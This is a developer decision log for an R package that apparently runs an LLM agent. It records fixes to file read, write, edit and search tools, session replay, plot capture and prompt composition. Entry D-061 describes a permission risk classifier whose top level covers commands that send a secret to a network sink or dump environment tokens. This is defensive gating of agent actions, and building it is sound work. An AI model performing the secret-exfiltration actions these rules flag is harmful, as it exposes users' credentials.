## D-047 - P09 r_env probe: LinkingTo never makes a package unloadable; loaded namespaces count as installed (2026-10-04)
- Rule: `env_probe_packages()` changes; the registry, `env_probe_deps()`, `env_probe_session()`,
  `env_probe_render()`, the `<r_env>` grammar and the cache are unchanged.
  1. Only Depends and Imports decide "Installed but NOT loadable"; LinkingTo never does (04
     section 7.9; 03 sections 7.3 and 7.5).
  2. With `lib = NULL` a loaded namespace is installed at `getNamespaceVersion()` (guarded by
     `isNamespaceLoaded()`, nothing loaded) with nothing missing; other packages use one
     `find.package()` per name, dependencies `env_probe_found()` (memoised).
  3. A directory without `Meta/package.rds` is silently not installed (checked before `readRDS()`);
     `env_probe_path()` applies this to dependencies, so a package importing one is "Installed but
     NOT loadable"; a loaded dependency counts as found.
- Known limits (plan design): no out-of-process load probe (a package whose shared object fails to
  load is listed installed); only direct Depends/Imports, without versions; a broken library can
  exceed the 450-token budget, which `prompt_freeze()` truncates with a diagnostic (04 section 7.7).
- Contract-visible: none.
- Tests: test-env-probe.R: 4 added blocks; the plan's `fake_lib()` gained `...` for DESCRIPTION
  fields. Evidence: progress/P09.md Task 5.

## D-048 - P10 read engine: DIB-checked BMP, magick notes, checked offsets, NUL means binary, bounded streaming (2026-10-04)
- Rule: the plan-literal `R/tool-read.R` defects are fixed as below.
  1. A file is a BMP only with a plausible DIB header: `bmp_header_ok()` checks file size, pixel
     offset, a core (12) or info (40-124) header, one plane and a standard bit depth (Pi `mime.ts`;
     report 01 sections 2.3 and 5).
  2. An image magick cannot decode is omitted with Pi's note
     `[Image omitted: could not be converted to a supported inline image format.]`
     (`process_image_magick()` under `tryCatch()`).
  3. `image_dims()` skips JPEG fill bytes (`FF FF`) before a marker and reads a BMP core header's
     16-bit dimensions.
  4. Offsets print without scientific notation (`Offset 100000 is beyond end of file`); `offset` and
     `limit` are checked within the integer range (`gptr_error_invalid_argument`); the window end is
     computed in double.
  5. A long line is cut on a UTF-8 boundary by `utf8_trim_partial()`, which drops only an incomplete
     final sequence.
  6. A first line cut by the token budget says `exceeds the <n> token limit`, not the 50 KB cap.
  7. The in-memory reader decodes with `decode_raw()` on the bytes with their BOM, as write and edit
     do.
  8. Streaming reader (files above 16 MiB): the 64 KB head is cut back to a character boundary
     before choosing the encoding; a CP1252 gap byte in a later window falls back to latin1; invalid
     UTF-8 there sets the lossy notice.
  9. A NUL anywhere means binary: `grepRaw()` over the whole in-memory file (ripgrep's rule, report
     11 section 2.2); the streaming reader checks its 64 KB head and each window.
  10. The streaming reader keeps at most `read_window_cap` (102,400) bytes of a window via
      `read_span()`; a longer first line is measured by scanning (`first_bytes`) and reported
      truncated; `read_text_window()` gained `cap = Inf`.
  11. The sparse-index cache keys on the normalised tool path (not P01's `path_key()`), size, mtime
      and `every`, compared by value, and holds one entry (D-147).
- Contract-visible: the token-limit wording of item 6 only; no other signature, class or text of
  `read_file()`, `read_lines_value()` or `gptr_lines` changed.
- Tests: test-tool-read.R: 15 added blocks (after the D-048 marker). Evidence: progress/P10.md
  Task 4.

## D-049 - P09 plot capture: offscreen default device without a human; reused numbers start a page; no PNG kept (2026-10-04)
- Rule: `R/eval-plots.R` changes; `plot_png()`'s signature and result, PNG size and devices, the
  heuristics and `fig.keep = "high"` are unchanged.
  1. `plot_begin()` sets `options(device = <closure>)` last, in "capture" mode and in every mode
     without a human; the closure opens another `pdf(NULL)` with its display list on
     (`plot_open_offscreen()`) and adds it to `ps$our_devs`; `plot_close()` restores the option,
     then closes every open device of `ps$our_devs`; with a human in "auto" mode the option is
     untouched; capture skips `ps$devs0` but never `ps$our_devs` (IC-67; 03 section 6.12: no
     `Rplots.pdf`).
  2. A new offscreen device clears `ps$last_dl` and `ps$last_k` for its number, so a reused number
     starts a new page; `plot_close()` drops `ps$last_dl`.
  3. `plot_png()` removes its PNG on exit; `plot_render_all()` removes the PNG of a failed replay
     (the `plot` events' PNGs stay).
- Known limits (plan design): in capture mode with user devices open, code that closes the private
  device draws uncaptured on a user device; a user file device with its display list off records a
  low-level addition alone (`NA` on failed replay); an explicit device opened at a number the
  private device used is closed by `plot_close()`; R tells devices apart only by number (report 12
  A5).
- Contract-visible: none.
- Tests: test-eval-plots.R: 5 added blocks. Evidence: progress/P09.md Task 6.

## D-050 - P06 reader and resume: skip unreadable entries, check ids, use the active path, undo failed rebuilds (2026-10-04)
- Rule: consumed by Task 14's `session_replay_new()`, P15's replay, P16's rewind and every
  `gptr_resume()` caller.
  1. `store_read()` skips a parsed line that is not a readable entry (no string `type`; an entry id
     that is not one non-empty string of at most 10000 bytes; a message `msg_from_json()` refuses)
     under the single `torn_line` diagnostic; an invalid `parentId` counts as missing, re-parenting
     to the previous entry (04 section 7.6, IC-59).
  2. Ids are checked before they name anything: `store_rebuild()` refuses a header id failing
     `check_session_id()`'s rule with `gptr_error_invalid_argument` (`arg = "x"`); `store_find()`
     returns `NULL` for a non-id string and matches file names with `endsWith()`;
     `gptr_resume(<directory>)` is `gptr_error_invalid_argument`; `session_id_ok()` holds the
     unchanged rule.
  3. Mode, model and frozen prompt come from the active path (04 section 6.5): the frozen prompt is
     the path's last `gptr.frozen` entry; `rebuild_model()` starts from its `model`, overridden by
     later `model_change` entries and answers.
  4. Every step after `session_new()` runs in `rebuild_fill()`; until it completes, `on.exit()` runs
     `session_undo()` under `suspendInterrupts()` (release this process's lock, `live_forget()`,
     restore `the$last`); errors and interrupts propagate unchanged (03 section 6.4).
  5. `rebuild_own()` drops a fork file's copied prefix (through `gptr.forkOf.entry`), so a rebuilt
     fork's usage is its own requests (04 section 6.5); no `forkOf.entry`, or one missing from the
     file, leaves the entries as they are.
  6. `iso_ms()` returns `NULL` for anything but one parsable ISO 8601 string; a usage row's start
     time falls back to the message's epoch-ms time, then the epoch; `created` falls back as for a
     missing time.
- Contract-visible: none amended; `gptr_resume()` of a directory or of a header id failing the
  session-id rule is `gptr_error_invalid_argument`.
- Tests: test-session-store.R: 6 added blocks (reader and rebuild robustness) plus an interrupt
  variant of the undo block. Evidence: progress/P06.md Task 13.

## D-051 - P10 write engine: as-given EOL, whole-character sample, umask mode, kernel ".." links, EACCES (2026-10-04)
- Rule: the plan-literal `R/tool-write.R` defects are fixed as below; the `EISDIR` check runs on the
  resolved target.
  1. An existing file without a line ending has no EOL convention: `write_conventions()` returns
     `eol = "asis"` and the content is written as given (encoding and BOM kept; Pi, report 01
     section 2.4).
  2. A 1 MiB sample shorter than the file (no BOM or a UTF-8 BOM) is cut back to a whole character
     with `utf8_trim_partial()` before `decode_raw()` (report 11 section 2.2).
  3. A file `write_bytes_keep_mode()` created gets mode 0666 less the umask (`write_atomic(mode =)`,
     D-147); an existing file keeps its mode; P01's `write_atomic()` default stays 0600 for gptr's
     state (progress/P01.md Task 8); Task 6's `Add File` inherits this.
  4. (superseded by D-147)
  5. (superseded by D-147)
  6. `tool_path_dir()` takes `dirname()` of the unmarked bytes (`fs_path()`) and re-marks UTF-8, so
     non-ASCII paths work in a C locale.
  7. A file that may be written but not read (mode 0200) is written as given, like a binary file,
     keeping its mode.
  8. An existing (link-resolved) target failing `file.access(target, 2L)` is refused before encoding
     with `EACCES: permission denied, open '<path>'` (`gptr_error_invalid_argument`); a read-only
     directory still fails in `write_atomic()` with `gptr_error_doc_write`.
- Contract-visible: none (`write_file()` and its result, `write_bytes_keep_mode()` unchanged).
- Tests: test-tool-write.R: 9 added blocks. Evidence: progress/P10.md Task 5.

## D-052 - P09 agent RNG streams: rng_swap() restores the generator kind after a user seed; word 2^31 is NA (2026-10-04)
- Rule: `rng_seeds()`/`rng_swap()` signatures, the IC-61 derivation, the state fields `seed` and
  `id` and the no-seed branch are unchanged.
  1. With a user seed, `rng_swap()` puts the user's vector back, runs `stats::rbinom(1L, 0L, 0.5)`
     (draws nothing; R re-reads the kind from the full vector, keeping a cached Box-Muller normal)
     inside `try(suppressWarnings(...), silent = TRUE)`, then assigns the vector again; `RNGkind()`,
     `set.seed()`, `sample()`, `runif()` stay unused (IC-61).
  2. `rng_seeds()` sets a reduced word of exactly 2^31 to `NA_integer_` before `as.integer()` (its
     two's-complement pattern; no warning).
- Contract-visible: none.
- Tests: test-eval-core.R: 8 added blocks (Task 7). Evidence: progress/P09.md Task 7.

## D-053 - P10 edit engine: whole-line hunks, one operation per file, safe deletes and moves, a checked shim (2026-10-04)
- Rule: the plan-literal `R/tool-edit.R` defects are fixed as below; signatures and result shapes
  are the plan's (04 section 7.10).
  1. A hunk with no context and nothing added also removes the line ending after a block that starts
     and ends a line (LF view, then its fuzzy normalisation), or the one before it at the end of a
     file without a final newline; a block inside a line stays a substring; uniqueness is checked on
     the widened text.
  2. `patch_apply()` refuses, before computing, two operations naming one file (by `patch_key()`):
     `Invalid patch: more than one operation names <path>; put all hunks of a file under one *** Update File.`;
     a move removes the name it moved (a link itself), not its target.
  3. An update-hunk line must start with " ", "-" or "+" (an empty line is empty context); another
     line, or an `*** Update File` without hunks (also with only `*** Move to`), is an
     `Invalid patch: ...` error.
  4. `*** Delete File` of a directory is refused before writing
     (`Could not delete file: <path>. Error code: EISDIR.`); removal uses `unlink(expand = FALSE)`
     and a failure is `gptr_error_doc_write`; an `*** Add File` without content lines writes an
     empty file.
  5. `patch_apply()`'s details add `fuzzy` and `reasons` (`edit_reasons()`), and `edit_from_patch()`
     returns them with `diff` = the patch's unified diff cut to 400 tokens (contract section 9.2,
     acceptance 6).
  6. Both diff views read only CRLF as LF, so a lone CR stays a byte.
  7. Only UTF-16/32 BOMs exempt a file from the NUL check: a NUL past byte 8,000 in a UTF-8 BOM file
     gives `Could not edit file: <path>. It is a binary file.`
  8. Pi's shim refuses an `oldText`/`newText` that is not one string:
     `Edit tool input is invalid. edits[<i>].<field> must be a string.`
     (`gptr_error_invalid_argument`); absent or `NULL` fields keep the defaults.
  9. `edit_envelope_of()` (so `edit_nested_input()`) puts `edits` through the shim first and returns
     the envelope string when the field is a one-element list.
  10. The shim decodes with P01's `json_decode()` (`jsonlite::parse_json()`), so a string naming a
      file or URL is never read (conventions section 6).
  11. `fixed_positions()` locates matches with `strsplit()` and byte counts (linear; leftmost,
      non-overlapping).
  12. `patch_remove()` calls `unlink(p, expand = FALSE)`: `*`, `?` and `[...]` in a deleted or moved
      name are literal.
  13. `patch_finish_move()` asks the file system after the write: an old name still a link is only
      unlinked; one reading as the bytes just written is the same entry and is renamed to the new
      spelling; any other is removed.
  14. `fixed_positions()` returns no position for an empty needle, so a whitespace-only `oldText`
      fails with Pi's `Could not find ...` text.
  15. `patch_key()` keys on the link target with its existing part `normalizePath()`d and, on a
      case-insensitive file system, folds the key (Unicode lower case and NFC via stringi, ASCII
      case without it); names not yet created compare exactly on a case-sensitive one.
  16. A block found only at the end of the fuzzy view is widened from the file's own last lines, so
      a removed last line takes its trailing whitespace; the line before keeps its bytes.
  17. A move onto an existing directory is refused before writing:
      `Could not move file: <path> to <dest>. Error code: EISDIR.`
- Contract-visible: none beyond the error texts of items 2-4, 7, 8, 14 and 17 and the
  `fuzzy`/`reasons`/`diff` of item 5.
- Tests: test-tool-edit.R: 15 added blocks (11 implementation, 4 for items 12-15). Evidence:
  progress/P10.md Task 6.

## D-054 - P09 Temporary skip of the gptr-shim test until P08's gptr_return(); closed by P08 Task 10 (2026-10-04)
- Rule: closed by P08 Task 10: the temporary `skip_if_not()` guard of "the gptr shim reaches gptr::
  when gptr is not visible from envir" is deleted, the body is unchanged and passes; `gptr_return()`
  was never stubbed.
- Contract-visible: `export(gptr_return)` and `man/gptr_return.Rd` taken in P08 Task 10 (D-123
  item 3), since `::` reads NAMESPACE exports under `load_all()`.
- Tests: test-eval-core.R: the shim test (2 expectations). Evidence: progress/P09.md Task 8;
  progress/P08.md Task 10.

## D-055 - P09 eval_r(): diff before plot rendering, binding kinds, UTF-8-safe names and code, sinks, printing (2026-10-04)
- Rule: `eval_r()` (`R/eval-core.R`) and `env_diff()` (`R/env-snapshot.R`) never throw on these
  inputs (04 section 2.2):
  1. Session changes are taken after `eval_restore()` and before plot rendering (`st$state1`), so
     gptr's own ragg/systemfonts/textshaping loads are never reported; a fresh state where nothing
     ran; the `TZDIR` rule stays.
  2. An added promise or active binding shows as `+ p <promise>` / `+ ab <active>`, unforced, as the
     `~` lines do.
  3. `env_diff()` orders names by their `env_text()` display (radix) and passes names, classes and
     shapes of `+`/`~`/`-` lines through `env_text()`, so non-ASCII and invalid names never throw
     and the lines are valid UTF-8 (IC-62; D-040 item 2); `workspace_lines()` is unchanged (R checks
     the encoding of a character first key only; its first key is numeric).
  4. Code that is not valid UTF-8 after `as_utf8()` is a `parse_error` and nothing runs (cannot
     arise in a non-UTF-8 locale; holds on R 4.2 through D-063 item 1).
  5. A message sink the code leaves open is reset by `eval_msg_sink_reset()` to stderr, or to the
     user's own message sink while its connection is open (never to a reused capture-connection
     number); the code's own connection stays open; the reset runs before the capture connection
     closes, and that close is in `tryCatch()` so no restore step is skipped.
  6. A visible object or function prints as the console does (`PrintValueEnv()`):
     `eval_print(value, envir)` evaluates `print(x)` in a short-lived child of the home, which is
     then unbound and detached (`parent.env(pe) = emptyenv()`, no function-frame copies); other
     values use `print(value)` (an empty symbol prints, never errors); S4 uses `show()`.
- Contract-visible: `parse_error` text "<gptr>: the code is not valid UTF-8 text; nothing was
  evaluated."; the `<promise>` and `<active>` diff lines. Signatures, `gptr_eval_result` fields,
  statuses and event types unchanged; no contract section amended.
- Tests: test-eval-core.R: 7 blocks (PNG rendering, promises and active bindings, non-ASCII names,
  invalid UTF-8 code, two message-sink blocks, home print methods); test-env-snapshot.R: "env_diff
  orders non-ASCII and invalid names and keeps them exact"; test-copy-eval.R: "values printed
  through the home's print methods leave the object in place". Evidence: progress/P09.md Task 8.

## D-056 - P06 replay functions: header and doc checked first, all-or-nothing reconstruction, cut-path rebuild (2026-10-04)
- Rule: `session_replay_apply()` and `session_replay_new()` (IC-45/IC-46 `document` route; consumed
  by P15 and P19):
  1. Before any lookup or record, `header$session` passes `check_session_id()` (D-050 item 2),
     `header$value` is one non-empty string, and `header$model` one non-empty string whose parts
     around its first `/` are non-empty (no `/`: kept as given, 04 section 11.5).
  2. `doc` defaults to `NULL`; `path`, `format`, `template`, `text` are one string or `NULL`,
     `code`, `output` character without NA; the plan's `replay_reconstruct(header, envir, doc)` is
     split into `replay_session_new(header, envir)`, `replay_reconstruct(s, header, doc)` and
     `replay_adopt()`; any failure after the session exists is undone by `session_undo()` (forget
     it, restore the last session, release the lock, remove the file this call created) and
     propagates unchanged; a rebuilt session relies on `store_rebuild()`'s own all-or-nothing
     (contract note in progress/P06.md Task 14).
  3. A header turn is one whole number >= 0, else unknown (`replay_turn()`): no cut for a rebuild,
     turn 1 for a reconstruction (always at least 1).
  4. A session rebuilt for a replay re-reads model, mode and frozen prompt from the cut path
     (`rebuild_model()`, `rebuild_mode()`, `rebuild_frozen()`; D-050 item 3: the frozen prompt only
     when the file is not foreign).
  5. A reconstructed answer says "its code is above" only when the `r` call is reconstructed;
     `last_text` stays `NA`.
  6. `history_source_of()` sets `history_source` in `store_rebuild()` (so `gptr_resume()`) and
     `replay_rebuild()`: `"reconstructed"` when the path holds a user message with source `replay`
     or an assistant message with api `replay`, else `"store"`.
- Contract-visible: `session_replay_new(block, header, envir, doc = NULL)` satisfies IC-46
  (section 15) and 04 section 7.6; `gptr_error_invalid_argument` with `arg` `"header$session"`,
  `"header$value"`, `"header$model"` or `"doc$<field>"`; a reconstructed history stays
  `"reconstructed"` after a rebuild from its file, so the IC-46 live-continuation notice is given.
  No section amended.
- Tests: test-session-object.R: 7 replay blocks (field checks, optional doc, header turn, cut-path
  model/mode/frozen, header model, failed reconstruction leaves nothing, reconstructed after
  rebuild). Evidence: progress/P06.md Task 14.

## D-057 - P10 grep, find and ls: non-ASCII names, a prefilter that never drops a match, every notice reported (2026-10-04)
- Rule: `R/tool-search.R` (report 11 sections 2.5 and 7.1 risk 3; report 21 section 2.1):
  1. `grep_candidates()` and `find_relevance()` take the last path component with
     `search_basename()` (regex, `as_utf8()`), never `basename()`, so non-ASCII names work in a
     non-UTF-8 locale (D-041 item 4, D-051 item 6; R 4.6 extensions: D-111 item 1).
  2. The whole-file `(?m)` prefilter keeps every file the per-line matcher matches: besides the
     plan's `\A`, `\z`, `\Z`, `\G`, leading verb and `(?s)`, it is off for `(*`, `(?!`, `(?<!`,
     `(?>`, `(?(`, an option group containing `-`, `^` or `x`, a possessive quantifier (`*+`, `++`,
     `?+`, `}+` after a quantifier brace), a backreference (`\1`-`\9`, `\g`, `\k`, `(?P=`), `\Q`,
     `\E` and `(?#`; a `fixed = TRUE, ignore_case = TRUE` pattern keeps it.
  3. `search_ls()` lists through `walk_list_dir()` (D-041 item 7), skips names that are not valid
     UTF-8 and counts them in an `invalid_names` attribute, as `walk_files()` does.
  4. The long-line window locator in `grep_cap_lines()` runs under `suppressWarnings()`; a failed
     locate starts the window at the line's beginning.
  5. A match-limit failure is always reported: empty texts and
     `print.gptr_matches()`/`print.gptr_files()` carry "results may be incomplete" when `incomplete`
     is set; a prefilter batch that warns is retried file by file and only files that hit the limit
     go to the per-line matcher; `incomplete` records only lines that hit the limit.
  6. `search_skipped_note()` gives "<n> file(s) larger than 20MB skipped" in the direct text and
     both prints, with or without rows, before the incomplete note; `search_find()` and
     `search_ls()` carry no `skipped_big`.
- Contract-visible: `search_ls()` results gain the `invalid_names` attribute; the incomplete and
  skipped-file notices appear in texts and prints that lacked them. No signature, class, column or
  other Pi text changes; no section amended. "In any locale" is amended by D-111 item 4.
- Tests: test-tool-search.R: 7 blocks (non-ASCII names in any locale, prefilter never drops a file,
  ls skips invalid UTF-8 names, long-line locate leaks no warning, match-limit reported, skipped
  file over 20 MB reported, ignorable text before a possessive +). Evidence: progress/P10.md Task 7.

## D-058 - P09 context pressure: own last request, unknown counts are no evidence, compact.should may fail (2026-10-04)
- Rule: `eval_pressure()` (`R/eval-format.R`); `eval_budget()` is plan-literal:
  1. Only the session's own usage rows count (`session == session_data(s)$id`), since `usage_add()`
     also charges ancestors (IC-66).
  2. When every token count of that row is `NA`, the check returns `FALSE` without asking
     `compact.should` (IC-74, 07 section 5); partly known rows sum their known counts.
  3. `compact.should` runs under `tryCatch(..., error = function(e) FALSE)`, as
     `run_compact_check()` does, so the formatter never throws (04 section 2.2).
- Contract-visible: none (`format_eval_result()` signature, fields and text layout unchanged).
- Tests: test-eval-format.R: "context pressure asks compact.should with twice the session's last
  request", "format_eval_result halves its budget while the session is under pressure". Evidence:
  progress/P09.md Task 9.

## D-059 - P06 ctx.kernel: session verbs need a session, set_model checks and settles, aborts stop calls (2026-10-04)
- Rule: `ctx_kernel()` (`R/agent-run.R`; IC-34, 04 section 10.6); member names, argument lists and
  P02's calling convention are the plan's:
  1. A process-level ctx (`ctx$session` `NULL`): `send`, `set_model`, `append_entry` signal
     `gptr_error_invalid_argument` with `arg = "ctx"`; `state` returns `NULL`.
  2. `ctx$run` falls back to the run id the ctx was created for (`ctx_new(session, run)`) when the
     kernel finds no run.
  3. `set_model(ref, thinking)` checks `thinking` against P05's levels (`arg = "thinking"`),
     resolves the reference purely (IC-74) and refuses a decision-only model (D-017) before anything
     changes, also inside a run; the level travels as the `:<level>` suffix (P05 clamps it) so every
     `model_change` entry carries it (`gptr$thinking`), a thinking-only change included;
     `run_target()` applies a pending switch the same way; router references are the plan's.
  4. `append_entry(type, data)` refuses, before appending, data `json_encode()` cannot encode
     (`arg = "data"`) and a resulting `gptr.<type>` (`arg = "type"`; 04 section 4.6).
  5. `send()` labels its own queue item (its position before the enqueue), not the last item.
  6. `abort()` while a tool executes or the run's status is `tools` only raises the abort signal
     (first reason kept); `dispatch_steps()` (`R/agent-dispatch.R`) checks it after the `tool_call`
     hooks and after `perm_check()`, and such a call gets "Tool call not executed: the run was
     aborted (<reason>)." with neither checkpointers nor tool run.
  7. Members act on the run executing on the call stack first (`run_current()` of the ctx's
     session), else `session_live(s)$run`, so a run settled while its tool executes still answers
     `ctx$aborted()` and `ctx$run`; `envir` falls back to the kept home; `set_model` applies at once
     to a settled run's session.
  8. `state()` seeds only from a named list (else starts empty); `ctx_ext_label("plugin:")` is
     `"plugin"`.
  9. A pending `set_model()` switch applies when the run settles (`run_apply_pending_model()` from
     `run_settle()`, any status): the run's end is the request boundary of 04 section 10.6 and
     IC-69; a failure there is a registry diagnostic (`event = "set_model"`) that never interrupts
     settlement.
  10. `run_request()` returns through `run_abort()` when the run is signalled or settled
      (`run_halted()`) after `run_target()`, after the `before_request` emit and after the
      `request_params` chain, so no transfer starts.
- Contract-visible: `arg` values `"ctx"`, `"thinking"`, `"data"`, `"type"`; `model_change` entries
  carry the thinking level; the aborted-call result text above; registry diagnostic
  `event = "set_model"`. No contract section amended.
- Tests: test-agent-run.R: 12 blocks, from "ctx_ext_label() takes a bare plugin name or a full
  source" to "inside a run set_model() refuses a decision-only model; a second abort keeps the
  reason". Evidence: progress/P06.md Task 15.

## D-060 - P11 risk_rule merge: a winning row replaces only supplied cells, NA keys dropped, fresh cache (2026-10-04)
- Rule: merging `risk_rule` records in `R/perm-classify.R` (04 section 10.2 row 33, section 11.15,
  IC-69); generators and checksums are the plan's (1492 and 434 rows):
  1. A winning row replaces only the cells it supplies (the record's columns, and in that row only
     non-NA cells), so raising a level keeps the shipped category and path argument; a new row gets
     `""` for missing and NA text cells.
  2. Rule rows with an NA `package`, `function` or `command` are dropped; an NA `subcommand` means
     `*`; factor columns become text.
  3. The table cache key hashes the records' name, rows and `lower` (`hash_xxh128()`), so a record
     registered again under the same name is seen.
- Contract-visible: none.
- Tests: test-perm-classify.R: "a risk_rule row keeps the shipped columns it does not supply", "a
  command risk_rule row with an NA subcommand covers every subcommand", "risk_table() sees a
  risk_rule registered again under the same name". Evidence: progress/P11.md Task 1.

## D-061 - P11 command, SQL and Python classifiers follow the classifier standard (A)-(C) (2026-10-05)
- Rule: (A) a level-0 row of the plan's risk-commands.csv is 0 only through its read-only reading
  (`risk_cmd_reads`: options, operands, program text; plain parameters and `*` globs stand as
  operands only where the reading allows); (B) a construct gptr does not model is at least 3
  (`not modelled: <construct>`); (C) 4 only for a literal critical or control target, a
  q()-equivalent, a readable level-4 command line or a secret with a network sink (6.8.1, IC-53/54).
- Rule: one path rule (`risk_target()`, shared with the R classifier; a directory written whole is
  control when P01 guards a child), one control rule, one literal scan of the text a line does not
  run (P11-S3), one env-dump token table and secret rule (`secret:` rows; P11-S12), one SQL lexing
  pass (literals in `<KEYWORD> statement` rows), the plan's Python rules widened. Items 1-24 and the
  open items are superseded.
- Contract-visible: none (plan call texts, fn values and both CSVs unchanged).
- Tests: test-perm-classify.R: plan Task 1-2 and D-060 blocks verbatim, five "(D-061)" blocks; 347
  of e8b2d19's 2,216 D-061 level cases change (level changes acknowledged by the maintainer
  2026-10-06). Evidence: progress/P11.md Task 2b.

## D-062 - P15 block headers: line breaks quoted, quoted values decoded on their bytes, keys matched exactly (2026-10-04)
- Rule: `doc_format_kv()`, `doc_parse_kv()`, `doc_block_status()` (`R/doc-blocks.R`); the contract
  11.5 marker grammar and the interfaces are unchanged:
  1. A value is quoted when it holds any of `[ \t\r\n"=\\]`, so a CR or LF in `value=` or
     `children=` never splits the one-line `BLOCK_OPEN` marker (11.5 only requires quoting values
     with spaces).
  2. Quoted values are decoded by `doc_unquote()`, R's parser on the literal's bytes
     (`str2lang(os_bytes(.))`, exact under `LC_ALL=C`; IC-62); `doc_str_literal()` writes JSON
     escapes, which R reads back (D-158); text that is not one string literal is kept as written.
  3. `doc_block_status()` reads header keys with `[[` (`shaz=` is not `sha=`, `statusx=` not
     `status=`).
  IC-74: a local model tag (`ollama/qwen3:8b`) holds no quote-class character and is written
  unquoted in `model=` (07 section 6, P15 row); no code.
- Contract-visible: none.
- Tests: test-doc-blocks.R: 15 expectations (2 for item 1, 1 for the IC-74 tag, "quoted header
  values are decoded on their bytes, also in a C locale", 2 for item 3); final PASS 59 (plan 44) in
  UTF-8 and C locales. Evidence: progress/P15.md Task 1.

## D-063 - CI hosted fixes: as_utf8() keeps non-UTF-8 bytes in a UTF-8 locale; six-stream wall on the mock's clock (2026-10-04)
- Rule: fixes beyond test portability for hosted runs 37213342336 (`b40b4d1`) and 37210924368
  (`51ba767`), where every R CMD check job failed (P01, P04):
  1. `as_utf8()` (`R/utils-encoding.R`; IC-62): in a UTF-8 locale an unknown-encoded string that is
     not valid UTF-8 keeps its bytes and is marked UTF-8 on every R version (R 4.2.3's `enc2utf8()`
     wrote `<xx>` text, so such code ran instead of D-055 item 4's `parse_error`); `enc2utf8()`, now
     inside `native_to_utf8()`, runs only for latin1 strings and, in other locales, native strings
     that are not valid UTF-8; non-UTF-8 locales are unchanged.
  2. The INFRA-01 six-stream wall (`test-http-reactor.R`; extends D-016 item 1) is measured on the
     mock's clock: each stream ends at its request's `came` (the end of the mock's wait that saw it;
     CI-77) + its scheduled length (`n * 0.25` s) + gptr's delivery latency (callback wall clock
     minus the mock's write of its last piece), less R's garbage collection between the pump
     iterations around that write and that delivery (`infra01_gc()`, `gc.time()`; CI-89); the bound
     stays 1.10 * 9 * 0.25 = 2.475 s; a latency below -0.05 s fails (mismatched writes); the message
     prints each stream's mock lateness, gptr latency and netted collection. A late mock no longer
     fails; late delivery by gptr, and any stop of the test process that is not a collection, still
     does. Hosted, 0.4 s stops failed about 3 of 1,650 executions (2026-10-12 to 2026-10-22);
     locally a full `gc()` after the preceding test files takes 0.25 s, and a full collection forced
     as the long streams end fails the unnetted wall 10 of 10 (2.480-2.626 s).
- Contract-visible: none.
- Tests: test-utils-encoding.R: "as_utf8() keeps bytes that are not UTF-8 in a UTF-8 locale, on
  every R version" (mocks `native_to_utf8()` with R 4.2.3's conversion); test-http-reactor.R:
  "INFRA-01 measurements catch late, stalled, batched and serialised delivery", "INFRA-01: six
  streams of 1.00-2.25 s finish within 10% of the slowest". Evidence: progress/infra.md Task CI-4;
  progress/fixes.md Tasks CI-77, CI-89.

## D-064 - P15 call scanner: UTF-8 parsing, parse data kept, exact ownership, computed prompts, pipe identity (2026-10-04)
- Rule: scanner and ownership functions (`R/doc-blocks.R`); interfaces and the contract 11.5
  ownership rule are unchanged; the internal call table gains column `ident` (item 6):
  1. `doc_parse_text()` parses `os_bytes(lines)` outside a UTF-8 locale and marked UTF-8 in one, so
     parse columns and `utils::getParseText()` count the same unit; prompt literals and call texts
     are decoded with `str2lang(os_bytes(.))` and pass `as_utf8()` (IC-62: exact prompt bytes under
     `LC_ALL=C`).
  2. `doc_parse_text()` sets `options(keep.parse.data = TRUE)` for the parse and restores it, since
     `sys.source()` turns it off.
  3. Ownership reads `call=`, the label column, site and anchor fields with `[[`; in
     `doc_run_owner()` a missing prompt hash never matches by prompt.
  4. `getParseData()` runs without `includeText = TRUE`; `getParseText()` reads call texts back
     (same results, about 18x faster).
  5. A given `prompt =` that is not a string literal gives prompt NA (the call is found by its
     text), never a later unnamed literal (6.1.1 step 2, 7.8); `prompt = NULL` or empty is not
     given; `` `prompt` = `` and `"prompt" =` bind as in R (`doc_arg_name()`).
  6. A native-pipe right-hand call's `ident` is the whole pipe expression's text (what `sys.call()`
     reports: chains, literal left sides, `_`); any other call's `ident` is its own text and `text`
     is unchanged; `doc_calls_have()` compares `ident` and the anchor `th` hashes it; the left side
     is the first unnamed argument (or the one holding `_`) for the prompt, so `"S" |> gptr("more")`
     prompts `"S"` (the runtime warns `two_prompts`).
  7. `doc_calls_have()` compares through `doc_call_norm()`, which drops srcref elements and srcref,
     srcfile and wholeSrcref attributes at every depth (not `utils::removeSource()`, complete for
     calls only from R 4.4.0; gptr supports R >= 4.2.0).
  8. magrittr `%>%`, `%T>%`, `%!>%`, `%<>%` (`SPECIAL` tokens, `doc_pipe_operands()`) count as
     pipes: `ident` inserts `.` as first argument unless an argument is `.` (`doc_dot_ident()`;
     `gptr(.)` without arguments); `%$%` calls as written; `.` is a symbol, so a literal left side
     is the prompt only via `prompt = .`, or when `.` is the first unnamed argument and no unnamed
     literal is given; a user-defined `%>%` is not recognised.
- Contract-visible: none.
- Tests: test-doc-blocks.R: 49 expectations in 9 blocks (C locale, parse memo, ownership,
  `sys.source()`, `prompt =`, call texts in both locales, native pipes, source references, magrittr
  pipes); final PASS 154 (plan 46) in UTF-8 and C locales. Evidence: progress/P15.md Task 2.

## D-065 - P07 composition: configured preset not explicit, tools.disable drops plugin tools, Pi's override rule (2026-10-04)
- Rule: `prompt_compose()`, `prompt_compose_preset()`, `prompt_tool_array()`,
  `prompt_sections_render()`, `prompt_system_overrides()` (`R/prompt-sections.R`); signatures and
  the frozen list are unchanged:
  1. A session's preset is explicit only when it differs from setting `preset`; `opts$preset` always
     wins (so `tools.presets` and IC-73's shipped `extended` defaults apply to real sessions; P08's
     `gateway_preset()` passes no preset the user did not name); `preset_tools()` gets
     `session = sid`, so a session's rank-0 preset composes (IC-69).
  2. Both `-name` run modifiers and the `tools.disable` setting (04 section 11.2) remove
     un-namespaced plugin direct tools (IC-37).
  3. A tool whose `available()` or `parameters()` errors, or whose schema is not a JSON Schema with
     `type = "object"` (04 section 9.1), is left out with a diagnostic, as `freeze_tool_decl()`
     does; a plain `FALSE` from `available()` stays silent.
  4. The core replacement (trusted `.gptr/SYSTEM.md`, the user's `SYSTEM.md`, a string
     `.opts$system`; 04 section 9.3, 03 section 7.3) carries attribute `core` and has no section
     budget; named overrides keep their section's budget; a blank replacement replaces nothing; a
     blank named override omits its section.
  5. An override of a registered section the preset excludes is dropped (IC-69: the preset decides
     inclusion); only unregistered names become T0 sections at order 760.
  6. A named override of an `r_session` fragment (`prompt_section` with `parent`) replaces its text
     inside the parent, or removes it for `NULL` or blank text.
- Contract-visible: none.
